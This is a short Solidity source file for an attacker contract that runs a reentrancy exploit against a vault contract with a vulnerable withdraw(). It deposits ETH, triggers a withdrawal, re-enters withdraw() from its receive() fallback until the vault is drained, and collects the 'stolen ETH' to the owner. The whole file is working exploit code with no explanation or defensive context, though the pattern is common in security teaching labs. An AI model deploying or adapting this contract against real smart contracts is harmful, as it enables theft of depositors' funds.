
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw() external;
    function balances(address) external view returns (uint256);
}

contract AttackerVulnerableVault {
    IVulnerableVault public vault;
    address public owner;

    bool public attacking;

    constructor(address _vault) {
        vault = IVulnerableVault(_vault);
        owner = msg.sender;
    }

    // Start the attack
    function attack() external payable {
        require(msg.sender == owner, "Not owner");
        require(msg.value > 0, "Send ETH first");
        require(!attacking, "Attack already started");

        attacking = true;

        // Deposit ETH into the vulnerable vault
        vault.deposit{value: msg.value}();

        // Trigger the vulnerable withdrawal
        vault.withdraw();
    }

    // Receive ETH and re-enter withdraw()
    receive() external payable {
        if (attacking && address(vault).balance >= 1 wei) {
            vault.withdraw();
        }
    }

    // Stop the attack and collect stolen ETH
    function collect() external {
        require(msg.sender == owner, "Not owner");

        attacking = false;

        (bool success, ) = payable(owner).call{
            value: address(this).balance
        }("");

        require(success, "Transfer failed");
    }

    function attackerBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
